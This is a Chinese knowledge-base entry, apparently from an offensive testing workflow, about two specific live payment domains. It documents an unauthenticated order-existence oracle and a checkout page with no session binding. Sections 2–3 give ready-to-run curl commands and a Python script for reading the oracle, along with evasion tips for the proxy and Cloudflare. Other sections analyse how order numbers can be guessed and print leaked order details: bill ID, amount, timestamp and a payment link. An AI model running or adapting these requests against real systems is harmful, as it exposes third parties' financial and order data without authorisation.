# pay.bei-bei.shop / pay.bei-bei.com：submit2.php 零凭据订单存在性 oracle + 收银台对象无会话绑定

> **与已有条目的分工（别重复手搓）**
> - `kb#27955`（epay-submit2-retry-judgement-delta-cf-md5-invalid）：主体是**写侧** —— `submit2.php?retry=1` 锁旁路、typeid 直达 `Channel::submit2`、五字段重写；顺带记了收银台可读。
> - `kb#27883`：epay submit2 retry 打法主体（原实例判据）。
> - **本文只记读侧**：把同一个 `GET /submit2.php?typeid=2&trade_no=<TN>` 重新标定成 **1-bit 存在性 oracle** 的两态字节/文案，并补齐「跨域同库」「收银台无会话绑定」「邻号不成立」三块证据。
>
> 注意：`kb#27955` 里 3486B「该订单已选择支付方式…」被当作「锁生效基线」；本文指出它同时就是 **oracle 的"存在"支** —— 因为该文案只在订单存在且已绑 type 时出现，不存在时是另一支。同一字节特征，两种用法。

## 0. 前置条件

- 零账号、零 Cookie、零 `Authorization`、零签名、零 `Referer`。
- 目标前置 Cloudflare，**必须直连**：`curl -sk --noproxy '*'`。走平台 mitm 代理会 TLS EOF 或改写响应体 → 全阴性假结论（本族最常见的踩坑）。
- 需要「知道」或「猜到」一个 19 位 `trade_no`：`yyMMddHHmmss`（12 位，可由下单时间推算）+ 7 位尾号。
- 全程只读 GET，串行 ≥1.5s；属资金系统，**只做点值抽样，不做区间扫描**。

## 1. 两态基线（判据 = content-length + 中文文案，**不要用 md5**）

### .shop

| 请求 | HTTP | size | 正文 |
|---|---|---|---|
| `GET /submit2.php?typeid=2&trade_no=<存在单>` | 200 | **3486B** | 该订单已选择支付方式，如需更换其他支付方式请返回网站重新下单 |
| `GET /submit2.php?typeid=2&trade_no=2000010100000000001` | 200 | **3459B** | 该订单号不存在，请返回来源地重新发起请求！ |
| `trade_no=abc` / 空值 / `2099123123595999999` / 同秒邻号 | 200 | 3459B | 同上「不存在」支（归一化后 328 字符逐字全等） |

⇒ 差 27B，文案完全不同，**1 请求 = 1 bit**。

### .com（同构）

| 请求 | HTTP | size | 正文 |
|---|---|---|---|
| `trade_no=<同一存在单>` | 200 | **2372B** | 该订单已选择支付方式… |
| `trade_no=2000010100000000001` | 200 | **2345B** | 该订单号不存在… |

也差 27B。**两个域用同一套判定逻辑、命中同一份订单库**。

### 两个必须知道的判据陷阱

1. **md5 不可用**：Cloudflare 每个响应尾部注入 `window.__CF$cv$params={r:'<每请求唯一 ray>',t:'<ts>'}`，同一 URL 复打 md5 必变。判据只能用 `size_download` + 归一化正文（去掉 CF 注入段后逐字比对）。
2. **不要用 `typeid=1` 做存在性判定**：本实例中 `typeid` 等于订单已绑 type 且不带 `retry` 时会**幂等放行**（200/1868B「正在为您跳转到支付页面」+ JS 跳转），会误判成"锁没落地"。存在性 oracle 固定用 `typeid=2`（或任何 != 已绑 type 的值）。

## 2. 完整可复现命令

```bash
H='https://pay.bei-bei.shop'; H2='https://pay.bei-bei.com'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
TN='<19位trade_no>'

# ① 存在支
curl -sk --noproxy '*' -A "$UA" -w '\n[http=%{http_code} size=%{size_download}]\n' \
  "$H/submit2.php?typeid=2&trade_no=$TN"

# ② 不存在支（负控）
curl -sk --noproxy '*' -A "$UA" -w '\n[http=%{http_code} size=%{size_download}]\n' \
  "$H/submit2.php?typeid=2&trade_no=2000010100000000001"

# ③ 无格式门
curl -sk --noproxy '*' -A "$UA" -w '\n[http=%{http_code} size=%{size_download}]\n' \
  "$H/submit2.php?typeid=2&trade_no=abc"

# ④ 跨域同库
curl -sk --noproxy '*' -A "$UA" -w '\n[http=%{http_code} size=%{size_download}]\n' \
  "$H2/submit2.php?typeid=2&trade_no=$TN"

# ⑤ 收银台对象（零 Cookie）
curl -sk --noproxy '*' -A "$UA" "$H/pay/alipay/$TN/?connect=1&network_retry=0" \
  | grep -oE '<dd id="(billId|createTime|productName)">[^<]*</dd>|¥[0-9.]+'
```

一次自动化判读（存在/不存在两支 + 任意字符串）：

```bash
python3 - <<'PY'
import subprocess, re
H="https://pay.bei-bei.shop"; UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0"
def get(u):
    r=subprocess.run(["curl","-sk","--noproxy","*","-A",UA,"-w","\n%{size_download}",u],
                     capture_output=True,text=True).stdout
    body,_,size=r.rpartition("\n")
    body=re.sub(r"<script>.*?__CF\$cv\$params.*?</script>","",body,flags=re.S)  # 去 CF 注入
    return int(size), body
for tn in ["<存在单>","2000010100000000001","abc"]:
    size,body=get(f"{H}/submit2.php?typeid=2&trade_no={tn}")
    print(tn, size, "存在" if "已选择支付方式" in body else ("不存在" if "不存在" in body else "??"))
PY
```

## 3. 收银台对象：只认 URL 里的 trade_no，不认会话

```
GET /pay/alipay/<TN>/?connect=1&network_retry=0      # 零 Cookie / 零 Authorization
```

- `.shop` → 200 / **约 7.3–7.4 KB**（实测 7381B，随单号与商品名长度小幅浮动）
- `.com`  → 200 / **约 6.2–6.3 KB**（实测 6267B）

可直接读到：

```html
<dd id="billId">2026111207335822494</dd>
<dd id="createTime">2026-11-12 07:33:58</dd>
<dd id="productName">BB20261112070444CCC4675E</dd>
¥74.88
https://api.huifu.com/hostingh5/?jump_id=H2026111207341500197472662&huifu_id=6666…6698
```

- 同一 `trade_no` 在 `.shop` 与 `.com` 返回 **billId / 金额 / 创建时间 / 商品名逐字段一致** ⇒ 服务端不把订单绑定到客户端会话，也不按入口域隔离。
- 不带 `?connect=1&network_retry=0` 只到中间页：`.com` 基础路径 → 200/2126B「正在准备付款」。
- 定性：这是 **object binding validation 缺失**（对象以 URL 单键放行），是后续"他人订单金额/商户单号/上游收银台跳转"泄露的通道；本条只登记读面，不做批量拉取。

## 4. trade_no 熵结构与危害边界（决定定级，务必照抄结论）

- 结构：`yyMMddHHmmss`（12 位明文时间）+ 7 位尾号 ⇒ 若已知大致下单时间，**未知量只剩 10^7**。
- 同秒 4 个邻位（`…22495` / `…22496` / `…22497` 及 ±1 秒）**全部落「不存在」** ⇒ 尾号不是秒内自增，而是跨秒延续/带跳号的全局序列 ⇒ **「由邻号推导他人订单」不成立**。
- 本轮 11 个非自有号（6 个自造 + 5 个时间序邻号）全部落「不存在」，**未取到任何他人订单、未执行扫描**。
- 因此：**只登记 oracle 存在 + 结构可推算，不主张订单库已被枚举**。定级 low；若后续从业务侧（分享链接/客服回执/短信）拿到真单号，危害直接升到"任意订单金额与商户单号读取"。

## 5. 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| `000` / TLS EOF / 空响应 | 走了平台代理。改 `curl -sk --noproxy '*'` 直连 |
| md5 比对每次都不一样 | Cloudflare 每响应注入唯一 `__CF$cv$params`，只能比 size + 归一化文案 |
| 用 `typeid=1` 判"订单存在/锁未落地" | 本实例 typeid=已绑 type 会幂等放行（1868B 跳转页），判据失效；oracle 固定用 `typeid=2` |
| 三种输入都回同一句「已选择支付方式」 | 说明该实例没有存在性分支（或你打到了缓存/通配页）；先跑不存在负控确认双态 |
| 收银台只有「正在准备付款」 | 缺 `?connect=1&network_retry=0` |
| 想先自建测试单 | 该实例 `/user/test.php`、`/user/ajax.php?act=testpay` 均 404（见 kb#27955 差异 3），只能复用既有真实单号或商户侧下单 |
| 期望 `/pay/pay/<TN>/` 出源码 | 该实例插件缺失，只回「插件方法不存在:pay」（kb#27582 不复现） |

## 6. 证伪条件（打出相反结果就别下这个结论）

1. 任意合法格式（含 `"abc"`）都回 3486B「已选择支付方式」 ⇒ 该分支是格式门/通配，不是真实查库，oracle 不成立。
2. 同一 `trade_no` 在 `.shop` / `.com` 返回不同 billId 或金额 ⇒ 两域非同一库，跨域结论撤回。
3. 携 Cookie 与不携 Cookie 的收银台响应有差异（如要求登录/返回空对象） ⇒ 存在会话绑定，第 3 节结论撤回。